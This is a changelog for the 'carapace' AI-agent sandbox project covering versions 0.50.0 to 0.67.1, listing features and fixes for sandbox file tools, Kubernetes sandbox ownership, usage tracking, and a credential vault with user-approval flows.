  - Collapse full-file reads to path-only summary to avoid duplicated 'read'.
  - Keep inclusive read ranges and cleaner write/replace wording in compact rows.

  Made-with: Cursor

## v0.67.1 (2026-04-07)


### Other


- 📋 docs: update roadmap
  ([`55d2f49`](https://github.com/thiesgerken/carapace/commit/55d2f49cb7e29a893989aa961c8a5a7a8ff694e4))

### ♻️ Refactoring


- ♻️ refactor(agent): disable unfinished read_memory tool
  ([`4bdfd2b`](https://github.com/thiesgerken/carapace/commit/4bdfd2b88ee7ee573bcfdb9b9a4d6b8ec84d9153))

  Remove the read_memory tool from the agent and safe-list so memory access only happens via sandbox workspace files for now. Update docs to stop advertising host-side memory reads until the feature is fully fleshed out.

  Made-with: Cursor

## v0.67.0 (2026-04-07)


### ✨ Features


- ✨ feat(frontend): humanize tool one-liners and polish write/replace panels
  ([`b4cd7c9`](https://github.com/thiesgerken/carapace/commit/b4cd7c9826ef57de69502ac0afb153e805ac9b27))

  - Make read/write/replace one-liners more natural-language and less key-value style.
  - Show label instead of and avoid duplicated wording.
  - Use line-based summaries (including equal-line compact form) and inclusive read ranges.
  - Keep highlighted write/replace payload views with tool output blocks where useful.

  Made-with: Cursor

## v0.66.0 (2026-04-07)


### ✨ Features


- ✨ feat(frontend): improve write/str_replace tool result UX
  ([`78b209a`](https://github.com/thiesgerken/carapace/commit/78b209a404ea84929a7670c404e00d20ec60de06))

  - Show write content and str_replace source/replacement as highlighted code.
  - Render str_replace source/replacement side-by-side on wider screens.
  - Streamline expanded panels by removing redundant metadata blocks.
  - Keep concise one-liners with line-count summaries and conditional replace_all.

  Made-with: Cursor

### 🐛 Bug Fixes


- 🐛 fix(sandbox): improve file_write result messaging
  ([`e30bb53`](https://github.com/thiesgerken/carapace/commit/e30bb532f7316dcfa4718113d1f18243ec4703eb))

  Return concise period-terminated success output with written line count for sandbox file writes, and include exit code details in fallback write errors.

  Made-with: Cursor

### ♻️ Refactoring


- ♻️ refactor(security): stop truncating tool call args in audit/events
  ([`e218cc6`](https://github.com/thiesgerken/carapace/commit/e218cc69c7dd576135c667a4efa465d248ed480a))

  Remove _truncate_args usage so tool call args are preserved in session and audit entries, including escalation metadata summaries.

  Made-with: Cursor

## v0.65.0 (2026-04-07)


### ✨ Features


- ✨ feat: replace edit/apply_patch with str_replace
  ([`a4f7898`](https://github.com/thiesgerken/carapace/commit/a4f7898e6f2e156a7416d0f057488552f2e640d9))

  Consolidate sandbox file editing around a single str_replace tool and remove diff-heavy edit outputs to keep agent context compact. Add replace_all semantics with original match line numbers in status messages, update safelist/docs/skill guidance, and cover the new script behavior with dedicated tests.

  Made-with: Cursor

## v0.64.1 (2026-04-06)


### 💄 UI/UX


- 💄 ui(frontend): split read tool metadata and code into separate cards
  ([`caa6c14`](https://github.com/thiesgerken/carapace/commit/caa6c148001bcfa48975d1b420a0c1527d99d734))

  Avoid nested borders on the code block; style error state on header and shell only.

  Made-with: Cursor

## v0.64.0 (2026-04-06)


### ✨ Features


- ✨ feat(frontend): split read tool result into metadata and highlighted body
  ([`9173efb`](https://github.com/thiesgerken/carapace/commit/9173efbe48c11a058f12a71a4378b7dfdd48440f))

  - Parse 24-dash separator to match sandbox read output; fence body with language from path.
  - Style read metadata like sentinel text; omit duplicate args block when split layout is used.

  Made-with: Cursor

- ✨ feat(sandbox): harden read tool with paging, caps, and binary handling
  ([`b2b9fae`](https://github.com/thiesgerken/carapace/commit/b2b9fae741de65f839774d8b37835ba5304fd58b))

  - Replace cat-based read with an inline Python script: line window (offset/limit),
    64Ki body char cap with truthful headers and partial-line truncation metadata.
  - Binary files return size and file(1) description only; NUL probe in first 64KiB.
  - Directory listing keeps ::DIR:: prefix; sandbox image installs the file package.
  - Add dashed separator between read metadata and body for UI/agent parsing.
  - Move sandbox exec script sources to container_scripts.py; gate read with offset/limit.
  - Add subprocess tests for the read script.

  Made-with: Cursor

## v0.63.0 (2026-04-06)


### ✨ Features


- ✨ feat: improve pull and slash-command result UX
  ([`932f184`](https://github.com/thiesgerken/carapace/commit/932f184c8ad41cc22ef4df71ce980c74b21cf92d))

  - Render message-only command_result payloads as prose in the web UI
  - Fix repeated /pull summary when merge is a no-op (compare HEAD before/after)
  - Human-readable pull text: revision line and bullet list of commit subjects

  Made-with: Cursor

## v0.62.0 (2026-04-06)


### ✨ Features


- ✨ feat(frontend): add copy Markdown control for assistant messages
  ([`b614480`](https://github.com/thiesgerken/carapace/commit/b6144804a65dccb56687cd3bbb595bb3f431a0f4))

  Made-with: Cursor

## v0.61.3 (2026-04-06)


### 🐛 Bug Fixes


- 🐛 force colored logging
  ([`5127fde`](https://github.com/thiesgerken/carapace/commit/5127fde124a26b928cf62ba019449875535fc5bb))

- 🐛 fix: pass explicit kr8s plural for Sandboxes (avoid sandboxess URL)
  ([`60881cc`](https://github.com/thiesgerken/carapace/commit/60881cc33d104e8a76a729351eecb1b0b0a93215))

  Made-with: Cursor

## v0.61.2 (2026-04-06)


### 🐛 Bug Fixes


- 🐛 fix: log Sandboxes owner lookup failures (403 RBAC vs 404 name)
  ([`968abd9`](https://github.com/thiesgerken/carapace/commit/968abd928224425f273f86de282da036123b0ff4))

  Made-with: Cursor

## v0.61.1 (2026-04-06)


### 🐛 Bug Fixes


- 🐛 fix: Sandboxes CRD schema must not mix properties with additionalProperties
  ([`b566274`](https://github.com/thiesgerken/carapace/commit/b566274f42c4178382996f8ae165e4ff8e731936))

  Made-with: Cursor

## v0.61.0 (2026-04-06)


### ✨ Features


- ✨Merge pull request #61 from thiesgerken/feat/sandbox-collection-owner
  ([`859774f`](https://github.com/thiesgerken/carapace/commit/859774fff972eca2c367631f17e8748aa4deca1b))

- ✨ feat: prefer SandboxCollection owner for sandbox StatefulSets
  ([`859774f`](https://github.com/thiesgerken/carapace/commit/859774fff972eca2c367631f17e8748aa4deca1b))

- ✨ feat: prefer SandboxCollection owner for sandbox StatefulSets
  ([`f9ffb84`](https://github.com/thiesgerken/carapace/commit/f9ffb84d442691d78290efc4a6ccec12774930c7))

  Introduce a SandboxCollection CRD as the preferred ownerReference anchor for runtime sandboxes while preserving Deployment fallback for safe rollout, and remove Argo Application owner lookup. Update Helm, RBAC, tests, and docs to reflect ownership-only CRD usage with no operator yet.

  Made-with: Cursor

### ♻️ Refactoring


- ♻️ refactor: rename SandboxCollection CRD to Sandboxes
  ([`3ef624a`](https://github.com/thiesgerken/carapace/commit/3ef624a3e61137a0833512da8cb357802dff0819))

  Made-with: Cursor

### Other


- Merge branch 'main' into feat/sandbox-collection-owner
  ([`90c2690`](https://github.com/thiesgerken/carapace/commit/90c2690a10ad517906cfe909c30802f3a5b5ff91))

- Merge remote-tracking branch 'origin/main' into feat/sandbox-collection-owner
  ([`bb395d4`](https://github.com/thiesgerken/carapace/commit/bb395d43f0759390520bd13989cf52573ec4a306))

### 🐛 Bug Fixes


- 🐛 fix: add unified as explicit dependency
  ([`13043c7`](https://github.com/thiesgerken/carapace/commit/13043c73a847f87ea888506083f9f4bd08ce317d))

## v0.60.1 (2026-04-06)


### 🐛 Bug Fixes


- 🐛 fix: add unified as explicit dependency
  ([`621aa1f`](https://github.com/thiesgerken/carapace/commit/621aa1feefb7494e73702460a8bda0797248d34c))

## v0.60.0 (2026-04-06)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`81a4173`](https://github.com/thiesgerken/carapace/commit/81a41738ebf00fc7dd2cfc358242cc95d76c799f))

## v0.59.1 (2026-04-06)


### ✨ Features


- ✨ feat: send full tool results to UI callbacks.
  ([`52f7435`](https://github.com/thiesgerken/carapace/commit/52f74354af78ab26c09220253ee01ab557b6b68a))

  Stop truncating tool_result callback output so UI rendering receives complete tool results; future command-length limits can be handled separately at execution time.

  Made-with: Cursor

- ✨ feat: simplify skill activation card rendering.
  ([`1e4e0d4`](https://github.com/thiesgerken/carapace/commit/1e4e0d4381f45e2ab5ad1c96a51b3ac687dedf16))

  Show a concise skill activation intent line and render use_skill output as markdown with YAML front matter highlighted for better readability.

  Made-with: Cursor

### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`2b54c69`](https://github.com/thiesgerken/carapace/commit/2b54c69b84a477e5a07e0677cec1a368e1f291f5))

## v0.59.0 (2026-04-06)


### 💄 UI/UX


- 💄 style: update body font size in globals.css
  ([`d19baac`](https://github.com/thiesgerken/carapace/commit/d19baac5165915ab0ee6e6f63d0c65a70316676b))

  Increase font size from 0.85em to 0.9em for improved readability in body styles across the application.

### ✨ Features


- ✨ feat: render exec details as shell transcript markdown.
  ([`148d18d`](https://github.com/thiesgerken/carapace/commit/148d18d4844226d75c1805024a1dc5fae1612e8d))

  Use markdown-based shell transcript rendering for expanded exec calls with a cleaner single-block UI, improved prompt styling, and tuned sizing/trimming for readable output.

  Made-with: Cursor

## v0.58.0 (2026-04-06)


### ✨ Features


- ✨ feat: add LaTeX math rendering in chat markdown.
  ([`aaff202`](https://github.com/thiesgerken/carapace/commit/aaff20209610dfe2302148939edbfa50eb9ca5c6))

  Enable inline and block formula rendering with remark-math + rehype-katex while preserving Shiki async highlighting, and update response guidance so math is emitted in supported delimiters.

  Made-with: Cursor

## v0.57.0 (2026-04-06)


### ✨ Features


- ✨ feat: chat markdown highlighting and code block UX
  ([`5ba01c3`](https://github.com/thiesgerken/carapace/commit/5ba01c3c4b5413741f8287753662c3c671638cf6))

  Add Shiki via rehype-pretty-code with MarkdownHooks, theme-aware CSS, copy button and language label, line numbers, and a 35-line scroll cap. Plain-fence fallback gets the same line numbers. Extend the agent system prompt for Markdown replies and fenced-code language tags. Ignore .pnpm-store in .gitignore.

  Made-with: Cursor

## v0.56.0 (2026-04-06)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`9ad9f90`](https://github.com/thiesgerken/carapace/commit/9ad9f9082d07b0ce9c9e6ef4099cc5b9960e6910))

- dev: add more ports to cors
  ([`802a352`](https://github.com/thiesgerken/carapace/commit/802a35248eeab0d548b25dff0da4f220a5ff72bd))

- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`daebdc0`](https://github.com/thiesgerken/carapace/commit/daebdc0316680a18fb490404ca81a383a39a022d))

### ✨ Features


- ✨ feat: show context cap percentage in /usage display
  ([`513cce2`](https://github.com/thiesgerken/carapace/commit/513cce2ef41d40d8c48d024da33f8586a366f0b4))

  - Enrich last_llm rows with context_cap_tokens and context_used_pct (config max_input_tokens or 200k default)
  - Web UsageView Tokens column: show pct next to token count; CLI Context table matches

  Made-with: Cursor

### 💄 UI/UX


- 💄 polish: improve tool call row layout and argument summary
  ([`ac88c27`](https://github.com/thiesgerken/carapace/commit/ac88c277b54a6fdeaa9c7dc4c3bd5dfd7a3ae9d0))

  Omit redundant key prefixes for exec/read/use_skill, use full-width flex truncation for arguments, and improve argument text contrast.

  Made-with: Cursor

## v0.55.0 (2026-04-06)


### Other


- 📋 docs: add todos to roadmap
  ([`c38c220`](https://github.com/thiesgerken/carapace/commit/c38c2208718508405dd809e90489810adaa17318))

### ✨ Features


- ✨ feat: structured available_models and context gauge from max_input_tokens
  ([`ef097b4`](https://github.com/thiesgerken/carapace/commit/ef097b4f689bb7addac8fa1233a53a21512845fb))

  - Add AvailableModelEntry (shorthand provider:name or mapping with optional max_input_tokens)
  - Merge/dedupe entries in SessionEngine; GET /api/models and /models return objects with id alias
  - TurnUsage includes canonical agent model id for WebSocket done/status
  - Frontend: fetch model descriptors, TokenGauge cap from config with 200k fallback
  - CLI /models prints structured available list; tests for parsing and merge last-wins

  Made-with: Cursor

## v0.54.2 (2026-04-06)


### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`da513a1`](https://github.com/thiesgerken/carapace/commit/da513a134636b000cdfa2b760424b1991d4dae30))

## v0.54.1 (2026-04-06)


### 💄 UI/UX


- 💄 typos and lints
  ([`d890665`](https://github.com/thiesgerken/carapace/commit/d890665c87d2190206eb2979e55f00b6fa5e1c26))

### ♻️ Refactoring


- ♻️ refactor: reorganize usage stuff into one file
  ([`70a87ed`](https://github.com/thiesgerken/carapace/commit/70a87edfed59a4a6baca738c8187e9089b85e237))

## v0.54.0 (2026-04-06)


### ✨ Features


- ✨Merge pull request #60 from thiesgerken/feature/context-breakdown
  ([`74e5ca8`](https://github.com/thiesgerken/carapace/commit/74e5ca85b1c64a7ab2d35ab1d8a14674ae1bfde2))

- ✨ feat: LLM request log with tiktoken context breakdown
  ([`74e5ca8`](https://github.com/thiesgerken/carapace/commit/74e5ca85b1c64a7ab2d35ab1d8a14674ae1bfde2))

- ✨ feat: LLM request log with tiktoken context breakdown
  ([`1e0d90f`](https://github.com/thiesgerken/carapace/commit/1e0d90f6bc80a2cd532951c25b9ba29a48aa7be9))

  Persist per-request API token counts and prompt-bucket percentages (system/user/assistant/tool calls/tool outputs) via LlmRequestLog; show Context section in web, CLI, and Matrix /usage; remove context_tokens; add tiktoken dependency.

  Made-with: Cursor

### Other


- show breakdown in the context gauge
  ([`d171b14`](https://github.com/thiesgerken/carapace/commit/d171b1473cc8d43816fb6bf928619ef6fe5480a9))

- styling
  ([`64a24f1`](https://github.com/thiesgerken/carapace/commit/64a24f1e5b81431bf29a6b2d3546c5716ccdec53))

## v0.53.0 (2026-04-05)


### ✨ Features


- ✨ feat: prefer Argo CD Application as sandbox owner on Kubernetes
  ([`89f24ba`](https://github.com/thiesgerken/carapace/commit/89f24ba882db8e2f3c815e21fe648c2ab5f12c9f))

  When owner refs are enabled and ownerTarget is auto (default), resolve an argoproj.io Application in the workload namespace before falling back to the server Deployment. Same-namespace owner refs are required by K8s.

  Helm sets server deployment name from the release and grants get/list on applications. Add sandbox.ownerTarget and optional argocdApplication overrides in values.

  Made-with: Cursor

### 🐛 Bug Fixes


- 🐛 fix: model title not running when first message was a slash command
  ([`ef4c3de`](https://github.com/thiesgerken/carapace/commit/ef4c3de1633427f7bf7eaaa908319c8edeef13d8))

## v0.52.2 (2026-04-05)


### 🐛 Bug Fixes


- 🐛 make it clear in the example skills and create skill skill how carapace.yaml works
  ([`7922bb8`](https://github.com/thiesgerken/carapace/commit/7922bb8f63a463cc5fecdc70715f77ab9c59a675))

- 🐛 swawp colors for shields in ui, safe-list -> auto
  ([`aca08e4`](https://github.com/thiesgerken/carapace/commit/aca08e41e0679831cd0806212766aad49074f861))

### Other


- 📝 docs: update security policy documentation
  ([`b378a14`](https://github.com/thiesgerken/carapace/commit/b378a14afbbf062283b27290fd7fabd82b8811d2))

  - Expanded the safe-list check to include additional tool names.
  - Revised the default security policy to clarify principles and threats.
  - Enhanced descriptions of the sentinel's role and decision-making criteria.
  - Streamlined guidance on handling network requests and skill activations.

  These changes improve clarity and comprehensiveness of the security measures in place.

## v0.52.1 (2026-04-03)


### 🐛 Bug Fixes


- 🐛 fix: probe Bitwarden sidecar via curl on 127.0.0.1
  ([`1103491`](https://github.com/thiesgerken/carapace/commit/1103491e80f6a3b5b0b78affced60e5bd8f164fe))

  tcpSocket probes target the pod IP while bw serve binds localhost only. Install curl in the sidecar image; use exec probes for startup, readiness, and POST /sync liveness.

  Made-with: Cursor

### Other


- Merge remote-tracking branch 'refs/remotes/origin/main'
  ([`5b4cab0`](https://github.com/thiesgerken/carapace/commit/5b4cab0af576720b3b78d5e4411f38fc9b80b504))

## v0.52.0 (2026-04-03)


### Other


- scale down bw-cli on dev
  ([`3f69588`](https://github.com/thiesgerken/carapace/commit/3f69588cf6f98c0f1ade5f9e8649454b2bc1eb45))

### ✨ Features


- ✨ feat: persist Bitwarden CLI data across restarts
  ([`0d42d7b`](https://github.com/thiesgerken/carapace/commit/0d42d7b452776516384c48553c92ebf069c2d837))

  - Set BITWARDENCLI_APPDATA_DIR under BW_DATA_DIR; cache server URL in carapace-state
  - Helm: optional PVC per sidecar (bitwarden.persistence, default enabled)
  - Docker Compose: named volume on /var/lib/bitwarden-cli
  - Document in chart README, bitwarden-cli README, quickstart, credentials

  Made-with: Cursor

## v0.51.0 (2026-04-03)


### Other


- comment
  ([`329a4f0`](https://github.com/thiesgerken/carapace/commit/329a4f0254212182fd4bd30aaafd914b60affe2e))

### ✨ Features


- ✨ feat: load Bitwarden creds from mounted secret files
  ([`2fefbf4`](https://github.com/thiesgerken/carapace/commit/2fefbf401d07bd01f406d30cca5adcf9c1e7bdaa))

  - Sidecar entrypoint reads BW_* from BW_SECRET_DIR (default /run/secrets/bitwarden)
    when env is unset, then unsets sensitive vars before bw serve
  - Helm: mount existingSecret at /run/secrets/bitwarden instead of envFrom
  - Document in bitwarden-cli/README.md and charts/carapace README/values

  Made-with: Cursor

## v0.50.0 (2026-04-03)


### ✨ Features


- ✨ Merge pull request #59 from thiesgerken/feature/credentials
  ([`360155d`](https://github.com/thiesgerken/carapace/commit/360155de7648d46d6aadc02d888648ae73afcaa5))

- ✨ feat: credential management system
  ([`360155d`](https://github.com/thiesgerken/carapace/commit/360155de7648d46d6aadc02d888648ae73afcaa5))

- ✨ feat: log sandbox tool exceptions for better error tracking
  ([`fe91b2e`](https://github.com/thiesgerken/carapace/commit/fe91b2e4964ccf53ccc87c0b24b7fc90b4bc5e68))

  - Introduced a new function `_log_sandbox_tool_exception` to log full tracebacks for sandbox tool failures.
  - Integrated this logging function into the error handling of file read, write, edit, apply patch, and exec operations to enhance debugging capabilities.

  Made-with: Cursor

- ✨ feat: context_tokens for usage bar and breakdown
  ([`4d8fd9d`](https://github.com/thiesgerken/carapace/commit/4d8fd9d9bae5d05e82df28b539cac8a88e38bb9e))

  Track last-LLM slice on ModelUsage; expose TurnUsage.context_tokens over WS. Web gauge uses it; /usage shows a Context column for categories only. CLI and Matrix usage tables match.

  Made-with: Cursor

- ✨ feat: show per-category usage cost
  ([`0da2b45`](https://github.com/thiesgerken/carapace/commit/0da2b45c465a0763fd2fdf7109abffe13adc1357))

  Track tokens per category and model for pricing, expose category_costs in /usage payload, and render Cost in By Category (web, CLI, Matrix).

  Made-with: Cursor

- ✨ feat: enhance skill management and asset synchronization
  ([`92d6072`](https://github.com/thiesgerken/carapace/commit/92d607236eaf668fec6bb2c6738e85a0ea419d33))

  Introduced a new function to recursively gather file paths from bundled skills and updated the knowledge directory synchronization process to copy these skills into the target directory when missing. Removed the previous seeding logic for skills in favor of this more dynamic approach.

  Made-with: Cursor

- ✨ feat: Matrix channel support for credential approvals
  ([`692fdb5`](https://github.com/thiesgerken/carapace/commit/692fdb5756b163defb175ad85f526556646cdab3))

  Phase 8 of credential management.

  - PendingCredentialApproval class in approval.py
  - MatrixSubscriber.on_credential_approval_request sends formatted
    credential request message (key icon, names, descriptions)
  - _on_reaction handles credential approval via emoji reactions
  - _resolve_pending handles /allow and /deny commands for credentials
  - CredentialApprovalResponse wired through submit_approval

  Made-with: Cursor

- ✨ feat: Vaultwarden backend and bw serve process management
  ([`9aef3a4`](https://github.com/thiesgerken/carapace/commit/9aef3a42199da1dd5c29eb6371b9a6e42d26957c))

  Phase 7 of credential management.

  - BwServeManager: handles bw login, unlock, serve lifecycle, periodic
    vault sync, and auto-restart; managed as a child process
  - VaultwardenBackend: talks to bw serve via httpx — fetch password by
    UUID, fetch item metadata, list/search items with exposure filtering
  - build_credential_registry is now async to support bw serve startup
  - Server lifespan calls shutdown_credential_registry on exit
  - Added bw_serve_port config field to CredentialBackendConfig

  Made-with: Cursor

- ✨ feat: ccred CLI helper and built-in credentials skill
  ([`fb5b623`](https://github.com/thiesgerken/carapace/commit/fb5b623d6954ec7d4aac1cfdc4ac3d1d527bcc63))

  Phase 6 of credential management.

  - ccred: stdlib-only Python CLI baked into sandbox image
    - `ccred list [-q query]`: list credential metadata
    - `ccred get <vault_path> [-o file]`: fetch value (blocks until approved)
    - Uses CARAPACE_API_URL for auth, no extra dependencies
  - Built-in credentials skill (SKILL.md) teaches the agent:
    - Auto-injection via carapace.yaml (env_var + file)
    - On-demand fetch with ccred
    - Security rules (never echo/log/return values)
  - Updated sandbox Dockerfile to include ccred

  Made-with: Cursor

- ✨ feat: credential approval card in frontend
  ([`2b9d253`](https://github.com/thiesgerken/carapace/commit/2b9d253ea6c3168edca406cb613104e31f33b835))

  Phase 5 of credential management: frontend UI integration.

  - CredentialApprovalRequest/Response types in types.ts
  - CredentialApprovalCard component (key icon, name/description list,
    approve/deny buttons — follows existing escalation card pattern)
  - chat-view.tsx handles credential_approval_request WS messages,
    sends credential_approval_response on user action
  - History loading supports credential approval events
  - Message component renders credential_approval chat messages

  Made-with: Cursor

- ✨ feat: wire credential auto-injection into use_skill tool
  ([`4733d55`](https://github.com/thiesgerken/carapace/commit/4733d55849ba42c5294615a6d7ac0bb531824815))

  Phase 4 of credential management: skill activation credential gating.

  - use_skill includes credential vault_paths in sentinel gate args
  - After approval, credentials are fetched from vault and injected:
    - env_var entries → session_env (persists across exec calls)
    - file entries → written to sandbox with mode 0400
  - CredentialRegistry added to Deps and wired through SessionEngine
  - Approved credentials recorded in session state and action log
  - Agent never sees credential values — only injection summary

  Made-with: Cursor

- ✨ feat: add credential REST endpoints, approval flow, and WS messages
  ([`34f5347`](https://github.com/thiesgerken/carapace/commit/34f5347bf100f9203c84de2cde92ec072236f6fc))

  Phase 3 of credential management: server endpoints and approval wiring.

  - GET /credentials (list/search) and GET /credentials/{vault_path} (fetch)
    on sandbox API with blocking approval flow
  - CredentialApprovalRequest/Response WebSocket messages
  - CredentialAccessEntry in security action log
  - SessionEngine.request_credential_approval() with queue-based blocking
  - on_credential_approval_request added to SessionSubscriber protocol
  - WebSocketSubscriber wired for credential approval + reconnect re-send
  - CredentialRegistry built in server lifespan

  Made-with: Cursor

- ✨ feat: add file vault backend, exposure filter, and credential registry
  ([`ab29fb1`](https://github.com/thiesgerken/carapace/commit/ab29fb198183b02cceccd4d39aa1c26ca302dee2))

  Phase 2 of credential management: vault backend implementation.

  - FileVaultBackend reads .env-format files, caches in memory
  - Exposure filter (expose allowlist / hide blocklist) per backend
  - CredentialRegistry dispatches vault_path prefixes to backends
  - build_credential_registry() factory from config
  - CredentialBackendConfig + CredentialsConfig added to Config model
  - Comprehensive tests for file backend, exposure, and registry

  Made-with: Cursor

- ✨ feat: add credential models, vault protocol, and session_env plumbing
  ([`12e6bcc`](https://github.com/thiesgerken/carapace/commit/12e6bcc8ef16293279016bf7d49502d81ba215a5))

  Phase 1 of credential management: models and wiring.

  - Add CredentialMetadata and SkillCredentialDecl models
  - Upgrade SessionState.approved_credentials to list[CredentialMetadata]
  - Replace MockCredentialBroker with VaultBackend protocol
  - Add session_env to SessionContainer, wired into every _exec() call
  - Inject CARAPACE_API_URL into sandbox environment
  - Update all callers and tests for the new types

  Made-with: Cursor

### 🐛 Bug Fixes


- 🐛 fix: survive vault HTTP errors during skill credential injection
  ([`2426f7f`](https://github.com/thiesgerken/carapace/commit/2426f7f8c3346f4840a8fc659e17350300b040db))

  Catch httpx transport and status errors around fetch_metadata and fetch; log warnings, report to the agent, and only approve/inject paths that succeeded so use_skill still completes after activate_skill.

  Made-with: Cursor

- 🐛 fix: count credentials once when both env and file inject
  ([`efc0a3f`](https://github.com/thiesgerken/carapace/commit/efc0a3f96d7a3ec114843e63aed923e4dca85a4f))

  _do_inject previously summed env and file placements, so one decl with both targets reported two credentials.

  Made-with: Cursor

- 🐛 fix: record vault_paths on credential approval response events
  ([`b2064ed`](https://github.com/thiesgerken/carapace/commit/b2064edbdec035e9db43b5291603a9d10a812c41))

  Stop reusing domain/command from domain-access escalation shape; keeps history and audits from misclassifying vault paths as network domains.

  Made-with: Cursor

- 🐛 fix: resolve sandbox Docker network from server container attachments
  ([`e782dd6`](https://github.com/thiesgerken/carapace/commit/e782dd606a8b60834923dbe7c37ba37c779f4f57))

  Prefer the network the Carapace container is already on (exact or *_{logical}) before listing by short name, so Compose-prefixed bridges are not missed and a duplicate carapace-sandbox network is not created.

  Made-with: Cursor

- 🐛 fix: handle relative paths for file credentials in registry
  ([`f2298a6`](https://github.com/thiesgerken/carapace/commit/f2298a632d35d6a592ece3a397917a4cd33ff93b))

  Updated the `build_credential_registry` function to correctly resolve relative paths for file credentials, ensuring they are properly combined with the data directory. Added a new test to verify the functionality of relative paths under the data directory.

  Made-with: Cursor

- 🐛 fix: safely re-inject file credentials after sandbox recreation
  ([`034441d`](https://github.com/thiesgerken/carapace/commit/034441d2fc5b55ddb762d5bbe642cc7601f7c795))

  Restore approved file credentials during skill sync after container recreation, including skills without a venv. Avoid lock re-entry by performing rebuild-time exec and file writes on the active container without nested _exec calls.

  Made-with: Cursor

- 🐛 fix: preserve session_env across container recreation
  ([`4fecda3`](https://github.com/thiesgerken/carapace/commit/4fecda35204441eca45a2dd850d0f0b90b137db9))

  _prepare_session_recreate discarded the SessionContainer including its session_env, so credential variables injected via set_session_env were silently lost when a sandbox was recreated after a ContainerGoneError. Stash the env before popping and restore it onto the replacement container.

  Made-with: Cursor

- 🐛 fix: accept credential approval events in history
  ([`ae6116a`](https://github.com/thiesgerken/carapace/commit/ae6116afcccd47becd9a7a5e5e9f69ae50dfd14c))

  Include credential approval role and payload fields in history API validation so persisted approval events are returned instead of being dropped during reconnect.

  Made-with: Cursor

- 🐛 fix: preserve ~ expansion in quoted file_write paths
  ([`f759e9f`](https://github.com/thiesgerken/carapace/commit/f759e9f159c6b48f98f7672df01ebcb6dfca6166))

  Keep `$HOME` unquoted for `~/` inputs when `quote=True` so shell expansion still works while path suffixes remain safely quoted.

  Made-with: Cursor

- 🐛 fix: render approved credential names in Matrix session output
  ([`b2db35c`](https://github.com/thiesgerken/carapace/commit/b2db35c3a0227cb2ac94113cf19e789f81ea6fba))

  Handle CredentialMetadata model instances in Matrix command formatting so /session shows clean credential names instead of Pydantic repr strings.

  Made-with: Cursor

- 🐛 fix: persist explanation in credential approval and drain queue on cancel
  ([`dc98158`](https://github.com/thiesgerken/carapace/commit/dc9815844f0c61a2fb1d274215490927112a886c))

  Explanation was passed to broadcast but not stored in pending_credential_approvals, so reconnecting clients lost context. credential_approval_queue was also never drained on new turns or signaled on cancel, risking stale decisions and hung waiters.

  Made-with: Cursor

- 🐛 fix: build credential registry before SessionEngine uses it
  ([`0acc510`](https://github.com/thiesgerken/carapace/commit/0acc510bfcc2fedff3d21bdaedf3daec2e07fc75))

  The engine was constructed with the uninitialized _credential_registry reference. Move registry construction before engine creation and inject it via set_credential_registry().

  Made-with: Cursor

- 🐛 fix: skip lines without '=' in file credential backend
  ([`9a4c22d`](https://github.com/thiesgerken/carapace/commit/9a4c22d898cb26f2be5427a87dde1ab84e85e308))

  str.partition() never returns None for the separator, so the old `value is not None` check always passed. Check the separator instead and log a warning for malformed lines.

  Made-with: Cursor

- 🐛 fix: send Basic Auth header in ccred requests
  ([`b215b86`](https://github.com/thiesgerken/carapace/commit/b215b86ef4b7dc7a996b121d1ae179c1409b61c5))

  urllib doesn't extract credentials from user:pass@host URLs automatically. Parse CARAPACE_API_URL, extract embedded credentials, and attach them as an Authorization header on every request.

  Made-with: Cursor

- 🐛 fix: use HTTPException for 401 in credential endpoints
  ([`cff109a`](https://github.com/thiesgerken/carapace/commit/cff109a7f2241137b3ea9efd9dd8d97635b52554))

  Replace Response(401) with HTTPException so the return type annotation is accurate and the OpenAPI schema stays consistent.

  Made-with: Cursor

### ♻️ Refactoring


- ♻️ refactor: pass credential registry into SessionEngine
  ([`e4f8f2a`](https://github.com/thiesgerken/carapace/commit/e4f8f2a9452cbc287dd29851253153052fb71797))

  Require CredentialRegistryProtocol on engine construction and Deps; build the registry before creating the engine in server lifespan. Remove set_credential_registry and the None registry code path in skill injection.

  Made-with: Cursor

- ♻️ refactor: return ExecResult from sandbox file ops
  ([`448f1ba`](https://github.com/thiesgerken/carapace/commit/448f1ba15b689c118995da1add28fc6106e6b547))

  file_write, file_edit, and file_apply_patch now expose exit_code and output like exec_command. Call sites use exit_code for failures instead of parsing message prefixes.

  Made-with: Cursor

- ♻️ refactor: dedupe sandbox exec and file-write paths
  ([`dd1a815`](https://github.com/thiesgerken/carapace/commit/dd1a815a88a4c48ddfddec41ee8e1d8cd25fb3c5))

  - Add _exec_in_container and route _exec through it (keep lock, bypass, retry)
  - Share _file_write_shell_command and _file_write_in_container
  - Unify skill venv build in _build_skill_venv_in_session

  Made-with: Cursor

- ♻️ refactor: unify credential backend shutdown interface
  ([`ed77c5b`](https://github.com/thiesgerken/carapace/commit/ed77c5b988e0bba4e5d00dcaafffc1f24638e7b4))

  Make registry shutdown backend-agnostic by requiring a close() method on all credential backends. This removes backend type checks and keeps lifecycle handling consistent as backends evolve.

  Made-with: Cursor

- ♻️ refactor: credential module cleanups
  ([`0604902`](https://github.com/thiesgerken/carapace/commit/06049024eb39895baa31c88302d9607a4c7abd96))

  - Remove dead HTTP 202 retry loop in ccred (server blocks until resolved)
  - Extract require_exposed() helper to DRY up is_exposed guard in backends
  - Validate that backend names don't contain '/' (vault_path separator)

  Made-with: Cursor

- ♻️ refactor: credential registry type safety and encapsulation
  ([`e1d3bbf`](https://github.com/thiesgerken/carapace/commit/e1d3bbf4420c833bc7aa1a44844ba499bd336015))

  - Add CredentialRegistryProtocol to replace Any typing in Deps and engine
  - Use CredentialBackendConfig discriminated union in CredentialsConfig.backends
  - Add assert_never exhaustiveness branch in build_credential_registry
  - Move shutdown logic into CredentialRegistry.close(), drop standalone function

  Made-with: Cursor

- ♻️ refactor: externalize bw serve, discriminated union config, bw-serve image
  ([`bc883de`](https://github.com/thiesgerken/carapace/commit/bc883de69c041927e220eccfdfc1e57fc0cd5b27))

  - Remove BwServeManager — Carapace no longer spawns bw serve; it expects
    an external sidecar (Docker Compose network_mode or K8s sidecar).
  - Rename VaultwardenBackend → BitwardenBackend, vaultwarden.py → bitwarden.py.
  - Replace flat CredentialBackendConfig with discriminated union
    (FileCredentialBackendConfig | BitwardenCredentialBackendConfig).
